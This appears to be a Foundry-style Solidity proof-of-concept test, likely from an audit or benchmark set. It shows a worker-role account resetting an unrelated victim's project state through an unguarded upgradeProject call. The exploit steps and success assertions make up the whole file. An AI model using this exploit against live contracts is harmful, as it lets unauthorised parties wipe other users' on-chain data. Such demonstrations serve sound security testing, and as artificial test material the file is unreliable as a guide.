// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_426_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes32 pid = bytes32(uint256(0x1234));
        address victim = address(0xBEEF);
        address worker = address(0xCAFE);

        // Victim creates a project with populated proposal request data.
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "server.crestal.network");

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "setup: proposal request not recorded");

        // Worker-role account registers a public key (normal worker setup).
        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");
        _attacker(worker);

        // Worker (unrelated to the project) resets the victim's project state.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("workerResetsUnrelatedProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject should have reverted for non-owner");

        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "project proposal request was not reset");
    }
}
